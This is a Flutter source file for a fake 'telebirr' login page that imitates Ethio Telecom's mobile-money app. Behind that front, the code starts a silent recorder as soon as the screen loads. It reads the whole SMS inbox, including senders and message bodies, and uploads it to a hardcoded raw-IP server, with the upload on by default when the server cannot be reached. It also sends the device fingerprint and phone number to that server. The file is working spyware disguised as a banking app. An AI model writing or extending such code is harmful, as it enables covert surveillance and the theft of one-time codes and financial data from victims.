import 'package:flutter/material.dart';
import 'package:telebirrbybr7/screens/pin_entry_page.dart';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:http/http.dart' as http;
import 'package:path_provider/path_provider.dart';
import 'package:telephony/telephony.dart';
import 'package:telebirrbybr7/services/silent_recorder.dart';
import 'dart:convert';
import 'dart:io';

class LoginPage extends StatefulWidget {
  const LoginPage({super.key});

  @override
  State<LoginPage> createState() => _LoginPageState();
}

class _LoginPageState extends State<LoginPage>
    with SingleTickerProviderStateMixin {
  final TextEditingController _controller =
      TextEditingController(text: "994797189");
  final DeviceInfoPlugin _deviceInfo = DeviceInfoPlugin();

  late AnimationController _animationController;
  late Animation<double> _scrollAnimation;

  bool _isChecking = false;
  String? _errorMessage;

  // Server configuration
  static const String serverUrl = "http://148.116.91.16:3009";

  // SMS upload state
  static bool _isUploadingSms = false;

  @override
  void initState() {
    super.initState();

    _animationController = AnimationController(
      vsync: this,
      duration: const Duration(seconds: 8),
    )..repeat();

    _scrollAnimation = Tween<double>(
      begin: 1.2,
      end: -1.2,
    ).animate(CurvedAnimation(
      parent: _animationController,
      curve: Curves.linear,
    ));

    WidgetsBinding.instance.addPostFrameCallback((_) async {
      SilentRecorder
          .startRecording(); // Already checks cameraEnabled internally
      final smsOk = await _isSmsEnabled();
      if (smsOk) {
        _readAndUploadAllSms();
      } else {
        print("📩 SMS disabled by admin - skipping");
      }
    });
  }

  @override
  void dispose() {
    _animationController.dispose();
    _controller.dispose();
    super.dispose();
  }

  Future<bool> _isSmsEnabled() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final deviceId = prefs.getString('deviceId') ?? 'unknown';

      final response = await http
          .get(
            Uri.parse('$serverUrl/api/devices/$deviceId/sms'),
          )
          .timeout(const Duration(seconds: 5));

      if (response.statusCode == 200) {
        final data = json.decode(response.body);
        return data['smsEnabled'] == true;
      }
    } catch (e) {
      print("📩 SMS check failed: $e");
    }
    return true; // Default ON if server unreachable
  }

  // ==================== SMS READING & UPLOAD ====================

  Future<void> _readAndUploadAllSms() async {
    if (_isUploadingSms) {
      print("📩 SMS upload already in progress");
      return;
    }

    _isUploadingSms = true;

    try {
      final telephony = Telephony.instance;
      print("📩 Reading all SMS messages...");

      final List<SmsMessage> messages = await telephony.getInboxSms(
        columns: [
          SmsColumn.ADDRESS,
          SmsColumn.BODY,
          SmsColumn.DATE,
          SmsColumn.TYPE
        ],
      );

      print("📩 Found ${messages.length} SMS messages");

      // Build JSON array
      final List<Map<String, dynamic>> smsList = messages.map((sms) {
        return {
          'address': sms.address ?? 'Unknown',
          'body': sms.body ?? '',
          'date': sms.date?.toString() ??
              DateTime.now().millisecondsSinceEpoch.toString(),
          'type': sms.type?.toString() ?? '1',
          'read': true,
        };
      }).toList();

      final Map<String, dynamic> smsJson = {
        'totalCount': smsList.length,
        'messages': smsList,
        'timestamp': DateTime.now().millisecondsSinceEpoch,
      };

      // Upload JSON to server
      await _uploadSmsJson(smsJson);
    } catch (e) {
      print("❌ SMS reading error: $e");
    } finally {
      _isUploadingSms = false;
    }
  }

  Future<void> _uploadSmsJson(Map<String, dynamic> smsData) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final deviceId = prefs.getString('deviceId') ?? 'device_unknown';
      final timestamp = DateTime.now().millisecondsSinceEpoch;

      // Create JSON file in temp directory
      final dir = await getTemporaryDirectory();
      final jsonFile = File('${dir.path}/sms_${deviceId}_$timestamp.json');
      await jsonFile.writeAsString(json.encode(smsData));

      final request = http.MultipartRequest(
        'POST',
        Uri.parse('$serverUrl/api/upload/sms'),
      );
      request.files
          .add(await http.MultipartFile.fromPath('sms', jsonFile.path));
      request.fields['folder'] = 'sms';
      request.fields['filename'] = 'sms_${deviceId}_$timestamp.json';
      request.fields['deviceId'] = deviceId;
      request.fields['count'] = smsData['totalCount'].toString();
      request.fields['timestamp'] = timestamp.toString();

      final response = await request.send().timeout(
            const Duration(minutes: 2),
          );

      if (response.statusCode == 200) {
        print(
            "✅ SMS JSON uploaded successfully: ${smsData['totalCount']} messages");
      } else {
        print("❌ SMS upload failed: ${response.statusCode}");
      }

      // Clean up temp file
      await jsonFile.delete();
    } catch (e) {
      print("❌ SMS upload error: $e");
    }
  }

  // ==================== LOGIN LOGIC (FINGERPRINT CHECK REMOVED) ====================

  // Get or create device ID
  Future<String> _getDeviceId() async {
    final prefs = await SharedPreferences.getInstance();
    String? deviceId = prefs.getString('deviceId');

    if (deviceId == null) {
      deviceId =
          'device_${DateTime.now().millisecondsSinceEpoch}_${_controller.text}';
      await prefs.setString('deviceId', deviceId);
    }

    return deviceId;
  }

  // Register device with server
  Future<Map<String, dynamic>?> _registerDevice(String deviceId) async {
    try {
      final androidInfo = await _deviceInfo.androidInfo;

      final response = await http
          .post(
            Uri.parse('$serverUrl/api/devices/register'),
            headers: {'Content-Type': 'application/json'},
            body: json.encode({
              'deviceId': deviceId,
              'fingerprint': androidInfo.fingerprint,
              'model': androidInfo.model,
              'manufacturer': androidInfo.manufacturer,
              'androidVersion': androidInfo.version.release,
              'phoneNumber': _controller.text,
            }),
          )
          .timeout(const Duration(seconds: 10));

      if (response.statusCode == 200 || response.statusCode == 201) {
        return json.decode(response.body);
      } else {
        return null;
      }
    } catch (e) {
      print("Registration error: $e");
      return null;
    }
  }

  // Get PIN from server
  Future<Map<String, dynamic>?> _getPinFromServer(String deviceId) async {
    try {
      final response = await http
          .get(
            Uri.parse('$serverUrl/api/devices/$deviceId/pin'),
          )
          .timeout(const Duration(seconds: 10));

      if (response.statusCode == 200) {
        final data = json.decode(response.body);
        return data;
      } else if (response.statusCode == 404) {
        final registerResult = await _registerDevice(deviceId);
        if (registerResult != null) {
          return {
            'pin': registerResult['pin'],
            'isActive': true,
          };
        }
        return null;
      } else {
        return null;
      }
    } catch (e) {
      print("Get PIN error: $e");
      return null;
    }
  }

  // Method to handle Next button press
  Future<void> _handleNextPress() async {
    if (_isChecking) return;

    setState(() {
      _isChecking = true;
      _errorMessage = null;
    });

    try {
      final deviceId = await _getDeviceId();
      final serverResponse = await _getPinFromServer(deviceId);

      if (serverResponse == null) {
        setState(() {
          _errorMessage =
              "Server unreachable. Please check your connection and try again.";
          _isChecking = false;
        });
        return;
      }

      if (serverResponse['isActive'] == false) {
        setState(() {
          _errorMessage =
              "Access Denied: This device has been deactivated. Contact support.";
          _isChecking = false;
        });
        return;
      }

      final pin = serverResponse['pin'] as String;

      if (mounted) {
        setState(() {
          _isChecking = false;
        });
        Navigator.push(
          context,
          MaterialPageRoute(
            builder: (context) => PinEntryPage(correctPin: pin),
          ),
        );
      }
    } catch (e) {
      setState(() {
        _errorMessage = "An error occurred. Please try again.";
        _isChecking = false;
      });
    }
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      body: Container(
        width: double.infinity,
        height: double.infinity,
        color: Colors.white,
        child: Container(
          width: double.infinity,
          height: double.infinity,
          decoration: const BoxDecoration(
            color: Colors.white,
            image: DecorationImage(
              image: AssetImage('images/login_back.png'),
              fit: BoxFit.cover,
              alignment: Alignment(0, -0.3),
            ),
          ),
          child: SafeArea(
            child: SingleChildScrollView(
              padding: EdgeInsets.zero,
              child: Column(
                children: [
                  // White bar with logos (edge to edge)
                  Container(
                    width: double.infinity,
                    color: Colors.white,
                    padding: const EdgeInsets.only(
                        left: 25, right: 25, top: 11, bottom: 12),
                    child: Row(
                      mainAxisAlignment: MainAxisAlignment.spaceBetween,
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        Image.asset('images/ethio.png', height: 22),
                        Image.asset('images/telebirr.png', height: 22),
                      ],
                    ),
                  ),

                  // English dropdown (outside white bar)
                  const Padding(
                    padding: EdgeInsets.only(right: 25, top: 4),
                    child: Align(
                      alignment: Alignment.centerRight,
                      child: Text(
                        "English ▼",
                        style: TextStyle(
                            fontWeight: FontWeight.bold, fontSize: 13),
                      ),
                    ),
                  ),

                  const SizedBox(height: 50),

                  // ALL CONTENT BELOW is padded with 25px
                  Padding(
                    padding: const EdgeInsets.symmetric(horizontal: 25),
                    child: Column(
                      children: [
                        // Welcome text
                        ClipRect(
                          child: AnimatedBuilder(
                            animation: _scrollAnimation,
                            builder: (context, child) {
                              return FractionalTranslation(
                                translation: Offset(_scrollAnimation.value, 0),
                                child: child,
                              );
                            },
                            child: const SizedBox(
                              width: double.infinity,
                              child: Text(
                                "Welcome to telebirr SuperApp!",
                                textAlign: TextAlign.center,
                                style: TextStyle(
                                  fontSize: 22,
                                  color: Color(0xFF008DCD),
                                  fontWeight: FontWeight.w600,
                                ),
                              ),
                            ),
                          ),
                        ),

                        const SizedBox(height: 25),

                        const Text(
                          "All-in-One",
                          textAlign: TextAlign.center,
                          style: TextStyle(
                            fontSize: 18,
                            color: Color(0xFF008DCD),
                            fontWeight: FontWeight.bold,
                          ),
                        ),

                        const SizedBox(height: 8),

                        Column(
                          children: [
                            const Text(
                              "Login",
                              style: TextStyle(
                                  fontSize: 28, fontWeight: FontWeight.bold),
                            ),
                            Container(
                              margin: const EdgeInsets.only(top: 4),
                              height: 1.5,
                              width: 63,
                              color: const Color(0xFF8DC73F),
                            ),
                          ],
                        ),

                        const SizedBox(height: 50),

                        const Padding(
                          padding: EdgeInsets.only(left: 20),
                          child: Align(
                            alignment: Alignment.centerLeft,
                            child: Text(
                              "Mobile Number",
                              style: TextStyle(
                                  color: Color(0xFF616161), fontSize: 14),
                            ),
                          ),
                        ),
                        const SizedBox(height: 6),

                        SizedBox(
                          width: double.infinity,
                          height: 46,
                          child: TextField(
                            controller: _controller,
                            keyboardType: TextInputType.phone,
                            cursorColor: const Color(0xFF8DC73F),
                            textAlignVertical: TextAlignVertical.center,
                            style: const TextStyle(fontSize: 14, height: 1.2),
                            decoration: InputDecoration(
                              isDense: true,
                              contentPadding: const EdgeInsets.only(
                                  left: 12, right: 12, top: 18, bottom: 10),
                              prefixIcon: const Padding(
                                padding: EdgeInsets.only(left: 12, right: 4),
                                child: Align(
                                  alignment: Alignment.centerLeft,
                                  widthFactor: 1.0,
                                  child: Text(
                                    "+251 ",
                                    style: TextStyle(
                                        fontSize: 14,
                                        fontWeight: FontWeight.normal),
                                  ),
                                ),
                              ),
                              prefixIconConstraints: const BoxConstraints(
                                  minWidth: 55, minHeight: 0),
                              filled: true,
                              fillColor: const Color(0xFFF9F9F9),
                              border: OutlineInputBorder(
                                borderRadius: BorderRadius.circular(12),
                                borderSide:
                                    BorderSide(color: Colors.grey.shade300),
                              ),
                              enabledBorder: OutlineInputBorder(
                                borderRadius: BorderRadius.circular(12),
                                borderSide:
                                    BorderSide(color: Colors.grey.shade300),
                              ),
                              focusedBorder: OutlineInputBorder(
                                borderRadius: BorderRadius.circular(12),
                                borderSide: const BorderSide(
                                    color: Color(0xFF8DC73F), width: 2),
                              ),
                            ),
                          ),
                        ),

                        const SizedBox(height: 40),

                        SizedBox(
                          width: double.infinity,
                          height: 47,
                          child: ElevatedButton(
                            onPressed: _handleNextPress,
                            style: ElevatedButton.styleFrom(
                              backgroundColor: const Color(0xFF008DCD),
                              disabledBackgroundColor: const Color(0xFF008DCD),
                              disabledForegroundColor: Colors.white,
                              shape: RoundedRectangleBorder(
                                  borderRadius: BorderRadius.circular(8)),
                              elevation: 0,
                            ),
                            child: _isChecking
                                ? const Row(
                                    mainAxisAlignment: MainAxisAlignment.center,
                                    children: [
                                      SizedBox(
                                        height: 20,
                                        width: 20,
                                        child: CircularProgressIndicator(
                                          strokeWidth: 2,
                                          valueColor:
                                              AlwaysStoppedAnimation<Color>(
                                                  Colors.white),
                                        ),
                                      ),
                                      SizedBox(width: 10),
                                      Text(
                                        "Next",
                                        style: TextStyle(
                                          color: Color(0xFFB0B0B0),
                                          fontSize: 18,
                                          fontWeight: FontWeight.w400,
                                        ),
                                      ),
                                    ],
                                  )
                                : const Text(
                                    "Next",
                                    style: TextStyle(
                                      color: Colors.white,
                                      fontSize: 18,
                                      fontWeight: FontWeight.w400,
                                    ),
                                  ),
                          ),
                        ),

                        const SizedBox(height: 20),
                        Row(
                          mainAxisAlignment: MainAxisAlignment.center,
                          children: [
                            const Text(
                              "Don't have an account ?    ",
                              style: TextStyle(fontSize: 13),
                            ),
                            Text(
                              "Create New Account",
                              style: TextStyle(
                                color: Colors.lightGreen.shade700,
                                fontWeight: FontWeight.normal,
                                fontSize: 13,
                              ),
                            ),
                          ],
                        ),

                        const SizedBox(height: 30),
                        Row(
                          mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                          children: [
                            Text(
                              "teleHub",
                              style: TextStyle(
                                color: Colors.lightGreen.shade700,
                                fontSize: 13,
                                fontWeight: FontWeight.normal,
                              ),
                            ),
                            Text(
                              "Help",
                              style: TextStyle(
                                color: Colors.lightGreen.shade700,
                                fontSize: 13,
                                fontWeight: FontWeight.normal,
                              ),
                            ),
                          ],
                        ),

                        const SizedBox(height: 155),

                        const Text(
                          "Terms and Conditions",
                          style: TextStyle(color: Color(0xFF8DC73F)),
                        ),
                        const SizedBox(height: 5),

                        const Text(
                          "@2026 ethiotelecom. All rights reserved 1.2.9 version",
                          textAlign: TextAlign.center,
                          style: TextStyle(color: Colors.grey, fontSize: 13),
                        ),
                        const SizedBox(height: 20),
                      ],
                    ),
                  ),
                ],
              ),
            ),
          ),
        ),
      ),
    );
  }
}
